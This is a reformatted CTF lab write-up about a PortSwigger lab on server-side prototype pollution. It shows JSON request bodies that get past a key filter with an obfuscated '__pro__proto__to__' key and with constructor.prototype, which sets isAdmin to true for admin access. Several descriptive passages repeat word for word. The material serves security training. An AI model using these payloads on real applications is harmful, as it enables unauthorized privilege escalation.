# Bypassing flawed input filters for server-side prototype pollution

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CECECE8571F84A72`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/Prototype-Pollution/Prototype-8/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Prototype-Pollution/Prototype-8/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `prototype_pollution`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Bypassing flawed input filters for server-side prototype pollution! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Bypassing flawed input filters for server-side prototype pollution! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Bypassing flawed input filters for server-side prototype pollution and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Find a prototype pollution source that you can use to add arbitrary properties to the global `Object.prototype
- Find a prototype pollution source that you can use to add arbitrary properties to the global `Object.prototype` (command 2)
- Find a prototype pollution source that you can use to add arbitrary properties to the global `Object.prototype` (command 3)

## Tools

burpsuite

## Phases

### exploitation: Exploitation

Home page: Login as user wiener: In here, we can update our billing and delivery address. Let's try to update it: Burp Suite HTTP history: When we clicked the "Submit" button, it'll send a POST request to /my-account/change-address, with parameter address_line_1, address_line_2, city, postcode, country, sessionId. If there's no error, the response will return a JSON data:

Documented artifact:
{
    "username": "wiener",
    "firstname": "Peter",
    "lastname": "Wiener",
    "address_line_1": "Wiener HQ",
    "address_line_2": "One Wiener Way",
    "city": "Wienerville",
    "postcode": "BU1 1RP",
    "country": "UK",
    "isAdmin": false
}

### exploitation: Find a prototype pollution source that you can use to add arbitrary properties to the global `Object.prototype`

Now, we can try to add arbitrary properties to the global Object.prototype via prototype pollution: However, it seems like we didn't polluted an arbitrary property? Now, websites often attempt to prevent or patch prototype pollution vulnerabilities by filtering suspicious keys like proto. This key sanitization approach is not a robust long-term solution as there are a number of ways it can potentially be bypassed. For example, an attacker can: Obfuscate the prohibited keywords so they're missed

Documented artifact:
{
    "address_line_1": "Wiener HQ",
    "address_line_2": "One Wiener Way",
    "city": "Wienerville",
    "postcode": "BU1 1RP",
    "country": "UK",
    "sessionId": "9zO14DRBcrJYKDNyCiBtv9R7Gkf04LMO",
    "__proto__": {
        "json spaces": 1
    }
}

### exploitation: Find a prototype pollution source that you can use to add arbitrary properties to the global `Object.prototype` (command 2)

Now, we can try to add arbitrary properties to the global Object.prototype via prototype pollution: However, it seems like we didn't polluted an arbitrary property? Now, websites often attempt to prevent or patch prototype pollution vulnerabilities by filtering suspicious keys like proto. This key sanitization approach is not a robust long-term solution as there are a number of ways it can potentially be bypassed. For example, an attacker can: Obfuscate the prohibited keywords so they're missed

Documented artifact:
{
    "address_line_1": "Wiener HQ",
    "address_line_2": "One Wiener Way",
    "city": "Wienerville",
    "postcode": "BU1 1RP",
    "country": "UK",
    "sessionId": "9zO14DRBcrJYKDNyCiBtv9R7Gkf04LMO",
    "__pro__proto__to__": {
        "foo": "bar"
    }
}

### exploitation: Find a prototype pollution source that you can use to add arbitrary properties to the global `Object.prototype` (command 3)

Now, we can try to add arbitrary properties to the global Object.prototype via prototype pollution: However, it seems like we didn't polluted an arbitrary property? Now, websites often attempt to prevent or patch prototype pollution vulnerabilities by filtering suspicious keys like proto. This key sanitization approach is not a robust long-term solution as there are a number of ways it can potentially be bypassed. For example, an attacker can: Obfuscate the prohibited keywords so they're missed

```js
myObject.constructor.prototype
```

### privilege_escalation: Identify a gadget property that you can use to escalate your privileges

In the response result, we see this: The isAdmin property is very interesting to us! What if we can leverage server-side prototype pollution to set that property's value to true?* Nice! We now became an administrator! Let's go to the admin panel and delete user carlos!

Documented artifact:
{
    "username": "wiener",
    "firstname": "Peter",
    "lastname": "Wiener",
    "address_line_1": "Wiener HQ",
    "address_line_2": "One Wiener Way",
    "city": "Wienerville",
    "postcode": "BU1 1RP",
    "country": "UK",
    "isAdmin": false
}

### privilege_escalation: Identify a gadget property that you can use to escalate your privileges (command 2)

In the response result, we see this: The isAdmin property is very interesting to us! What if we can leverage server-side prototype pollution to set that property's value to true?* Nice! We now became an administrator! Let's go to the admin panel and delete user carlos!

Documented artifact:
{
    "address_line_1": "Wiener HQ",
    "address_line_2": "One Wiener Way",
    "city": "Wienerville",
    "postcode": "BU1 1RP",
    "country": "UK",
    "sessionId": "9zO14DRBcrJYKDNyCiBtv9R7Gkf04LMO",
    "constructor": {
        "prototype": {
            "isAdmin": true
        }
    }
}

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/Prototype-Pollution/Prototype-8/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Prototype-Pollution/Prototype-8/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
